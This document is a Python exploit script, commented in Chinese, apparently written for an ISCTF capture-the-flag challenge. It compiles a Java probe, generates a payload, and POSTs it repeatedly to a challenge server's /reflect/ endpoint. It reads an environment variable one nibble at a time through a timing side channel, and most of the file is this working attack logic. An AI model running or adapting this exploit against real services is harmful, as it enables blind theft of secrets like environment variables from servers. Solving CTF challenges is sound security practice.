#!/usr/bin/env python3
# flagread.py —— 读环境变量的完整值（含开头 ISCTF{ 和结尾 }），两枚 nibble 拼一个 ASCII 字符
# 探针用 Scan.java（已按 ASCII 半字节读完整值：偶数=低4位, 奇数=高4位；编码参数与 ScanEnv.java 统一：600ms档距/15000ms哨兵）
# 读一位打印一位、写盘一次；中断后重跑自动从进度文件续读
import os, re, subprocess, sys, time
import http.client
from urllib.parse import urlsplit, urlencode

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
LATCH = os.path.join(os.path.dirname(ROOT), "originals", "latch.jar")
CLASSES = os.path.join(ROOT, "classes")
os.chdir(HERE)

HOST      = "http://challenge.imxbt.cn:31415/reflect/"  # ← 当前环境端口
START     = 0      # 从第几个【半字节】开始；有进度文件时以进度为准
END       = 200    # 半字节上限（100 个字符）
GAP       = 1.0    # 每发间隔秒，别调太小
WARMUP    = 1      # 预热发数：实测只有第1发是冷启动(约4.2s)，1发即耗掉，后续在正常抖动范围
CHECK_HEX = True   # 校验拼出的字符：主体须是 hex，边界须是 flag{}/ISCTF{}，否则自动重打
MAX_RETRY = 3      # 同一位最多重打次数
RESET_PROGRESS = False  # 进度已用"取最小t"重读且可信（fla已对）；只有怀疑脏数据时才改 True 手动开

# —— 发包方式：长连接复用（减小误差的关键） ——
# 原 curl 每次新建 TCP 连接（DNS+握手+进程启动），实测开销 91~256ms，抖动大。
# 改用 http.client 长连接：首连之后复用同一 socket，开销只剩服务端 sleep + 少量传输，
# 实测可降到几 ms，err 更接近 0、快路径几乎必定命中。连断自动重连。若服务端强制短连接
# 导致异常，把 USE_KEEPALIVE 改 False 回退到原 curl 实现。
USE_KEEPALIVE = True

# —— 抗抖动：自适应采样（快路径 + 兜底） ——
# BASE_S=3.1 时 err = 开销ms - 100。安全窗口 = 开销<400ms（见下方 decode）。
# 真档 err 全部落在 (-100, 300)，所以快路径判据放到 [-160, 300] 能覆盖全部真档，
# 命中率 ~93%（实测28样本）；只有开销>540ms 的极端抖动会伪装进来，由 CHECK_HEX 兜底重打。
# 注意：曾把 BASE_S 改成 3.0 想让 err=真实开销，但安全窗口缩到 300ms，命中率暴跌——已回退。
FAST_LO = -160     # 快路径 err 下界
FAST_HI = 300      # 快路径 err 上界（=TOL_MS，覆盖全部真档）
SAMPLES = 3        # 兜底时最多采样次数

# —— 时间编码参数：必须与 ScanEnv.java 里的常量逐项一致 ——
BASE_S     = 3.1    # 基准秒（Java 3000ms + 约100ms 典型开销）。3.1 给真档留 400ms 安全窗口，勿改 3.0
STEP_MS    = 600    # 每档毫秒（原 300，加大抗抖动；与 ScanEnv.STEP_MS 一致）
TOL_MS     = 300    # 解码容差，取半档距
SENTINEL_S = 13.5   # 哨兵阈值秒：正常最大约 12.1s(3.1+0.6*15)，哨兵约 15.1s

SRC = "Scan.java"
OUT = "../payloads/payload_sca.txt"
PROGRESS = "scan_progress.txt"

HEX = "0123456789abcdef"

def set_idx(i):
    s = open(SRC, encoding="utf-8").read()
    s2, n = re.subn(r'(static\s+final\s+int\s+IDX\s*=\s*)\d+',
                    lambda m: m.group(1) + str(i), s)
    if n != 1:
        print(f"没找到 {SRC} 的 IDX 定义"); sys.exit(1)
    open(SRC, "w", encoding="utf-8").write(s2)

def make_payload():
    # 类名从 SRC 派生，避免 SRC 改了、编译命令却没改的不一致
    cls = os.path.splitext(os.path.basename(SRC))[0] + ".class"
    os.makedirs(CLASSES, exist_ok=True)   # 用绝对路径：避免 os.chdir(HERE) 后在 codes/ 下建空壳 classes/
    r = subprocess.run(f"javac -cp '{LATCH}' -d '{CLASSES}' {SRC}",
                       shell=True, capture_output=True, text=True)
    if r.returncode:
        print(f"{SRC} 编译失败:\n" + r.stderr); sys.exit(1)
    r = subprocess.run(f"java -cp '{CLASSES}:{LATCH}' Gen '{CLASSES}/{cls}'",
                       shell=True, capture_output=True, text=True)
    if r.returncode or not r.stdout.strip():
        print("生成 payload 失败:\n" + r.stderr); sys.exit(1)
    return r.stdout.strip()

def _post_curl(b64):
    """原实现：每发一个 curl 子进程，新建 TCP 连接。作为回退方案。"""
    open(OUT, "w").write(b64)
    cmd = ('curl -s -o /dev/null -w "%{time_total}" -X POST '
           '--data-urlencode "b64@' + OUT + '" "' + HOST + '"')
    r = subprocess.run(cmd, shell=True, capture_output=True, text=True)
    try:
        return float(r.stdout.strip())
    except ValueError:
        print("curl 没返回时间:" + repr(r.stdout) + " " + r.stderr); sys.exit(1)

_u = urlsplit(HOST)
_UHOST = _u.hostname
_UPORT = _u.port or (443 if _u.scheme == "https" else 80)
_UPATH = _u.path or "/"
_CONN = None

def _new_conn():
    if _u.scheme == "https":
        import ssl
        return http.client.HTTPSConnection(_UHOST, _UPORT, timeout=60)
    return http.client.HTTPConnection(_UHOST, _UPORT, timeout=60)

def _post_keepalive(b64):
    """长连接复用：同一 socket 连发，省掉 DNS/握手/进程启动，开销降到几 ms。
    返回 time_total（秒），语义与 curl 的 %{time_total} 一致。断连自动重连一次。"""
    global _CONN
    body = urlencode({"b64": b64})   # 等价 curl --data-urlencode b64=...
    headers = {"Content-Type": "application/x-www-form-urlencoded"}
    for attempt in range(2):
        try:
            if _CONN is None:
                _CONN = _new_conn()
            t0 = time.perf_counter()
            _CONN.request("POST", _UPATH, body=body, headers=headers)
            resp = _CONN.getresponse()
            resp.read()
            return time.perf_counter() - t0
        except Exception as e:
            try:
                if _CONN is not None:
                    _CONN.close()
            except Exception:
                pass
            _CONN = None
            if attempt == 0:
                continue                      # 首连失败/连接被服务端关闭 -> 重连重试一次
            print("长连接发包失败:" + repr(e)); sys.exit(1)

def post(b64):
    return _post_keepalive(b64) if USE_KEEPALIVE else _post_curl(b64)

def decode(t):
    rem = round((t - BASE_S) * 1000)
    h = max(0, min(15, round(rem / STEP_MS)))
    err = rem - STEP_MS * h
    if abs(err) > TOL_MS:
        return None, None
    return h, err

def sample(b64):
    """自适应采样：返回 (t, h, err, 用了几发)。
    快路径：首发 FAST_LO <= err <= FAST_HI（真档区间）1 发即采信；
    兜底：err 越界则补采到 SAMPLES 发，取最小 t（最小开销=最可信真值）。哨兵发到即止。"""
    t = post(b64)
    h, err = decode(t)
    if t > SENTINEL_S:                      # 哨兵，1 发确定
        return t, h, err, 1
    if h is not None and err is not None and FAST_LO <= err <= FAST_HI:
        return t, h, err, 1                 # 快路径：真档，1 发
    # 兜底：补采取最小 t
    cand = [t]
    for _ in range(SAMPLES - 1):
        time.sleep(GAP)
        tk = post(b64)
        cand.append(tk)
        if tk > SENTINEL_S:
            break
    tm = min(cand)
    hm, em = decode(tm)
    return tm, hm, em, len(cand)

def joined(ns):
    """两枚 nibble 拼回一个字符"""
    return ''.join(chr(ns[j] | (ns[j+1] << 4)) for j in range(0, len(ns)-1, 2))

def ferr(e):
    return f"{e:+4d}" if e is not None else "  --"

# 允许字符集：主体 hex + flag 边界字符。拼出的字符不在此集即判为读错
ALLOWED = set("0123456789abcdef") | set("flag{}ISCTF")

def valid_char(ch):
    return ch in ALLOWED

def save_progress(ns, base):
    """全量重写进度文件，回退时不会留残留行"""
    with open(PROGRESS, "w", encoding="utf-8") as f:
        for k, nib in enumerate(ns):
            f.write(f"{base+k} {HEX[nib]}\n")

print(f"HOST={HOST}  END={END}  GAP={GAP}  WARMUP={WARMUP}")

# 预热：服务端首次请求有冷启动开销（类加载/JIT/建连），t 会偏大约 1.2s，
# 导致第一个字符解错（f 的低4位 6 被解成 10 → 拼出 j）。先发 WARMUP 发丢弃。
for _ in range(WARMUP):
    set_idx(START)
    w = make_payload()
    tw = post(w)
    print(f"预热 {_+1}/{WARMUP}: t={tw:.3f}（丢弃，不计入结果）", flush=True)
    time.sleep(GAP)

# 断点续读：进度文件每行 "idx nib"
# 旧进度可能含翻档错值（如 idx1=7 实为 6），默认先备份再重置，避免带着错值往下拼
if RESET_PROGRESS and os.path.exists(PROGRESS) and os.path.getsize(PROGRESS) > 0:
    bak = PROGRESS + ".bad-" + time.strftime("%Y%m%d-%H%M%S")
    os.rename(PROGRESS, bak)
    print(f"已备份旧进度 -> {bak}（因采样判据已变，从头重读）", flush=True)

nibs, errs = [], []
if os.path.exists(PROGRESS):
    for line in open(PROGRESS, encoding="utf-8"):
        m = re.match(r"\s*\d+\s+([0-9a-fA-F])", line)
        if m:
            nibs.append(int(m.group(1), 16))
            errs.append(None)          # 历史 err 不存盘，显示 --
    if nibs:
        print(f"检测到进度：已读 {len(nibs)} 半字节，从 idx={START + len(nibs)} 续读")

print("  idx对     字符   err低/高     采样  累计串")
i = START + len(nibs)
retry = 0
while i < END:
    set_idx(i)
    b64 = make_payload()
    t, h, err, n = sample(b64)
    if t > SENTINEL_S:
        print(f"[{i:3d}] t={t:.3f} 哨兵 -> 读完")
        break
    if h is None:
        print(f"[{i:3d}] t={t:.3f} 解码无效（采样 {n} 发仍无安全值）-> 停止")
        break
    nibs.append(h)
    errs.append(err)
    i += 1

    # 每两枚 nibble 凑一个字符：校验 + 重打
    if len(nibs) % 2 == 0:
        ch = chr(nibs[-2] | (nibs[-1] << 4))
        if CHECK_HEX and not valid_char(ch):
            if retry < MAX_RETRY:
                retry += 1
                # 回退这两枚，重打该字符
                print(f"[{i-2:3d},{i-1:3d}] 读到非法字符 {ch!r} -> 重打 {retry}/{MAX_RETRY}", flush=True)
                nibs.pop(); nibs.pop()
                errs.pop(); errs.pop()
                i -= 2
                save_progress(nibs, START)
                time.sleep(GAP)
                continue
            else:
                print(f"[{i-2:3d},{i-1:3d}] 重打 {MAX_RETRY} 次仍是 {ch!r} -> 保留并继续（请人工核对）", flush=True)
        retry = 0
        print(f"[{i-2:3d},{i-1:3d}]  {ch}   {ferr(errs[-2])}/{ferr(errs[-1])}ms  x{n}  -> {joined(nibs)}", flush=True)

    with open(PROGRESS, "a", encoding="utf-8") as f:
        f.write(f"{i-1} {HEX[h]}\n")
    time.sleep(GAP)

print(f"\n完整值: {joined(nibs)}")
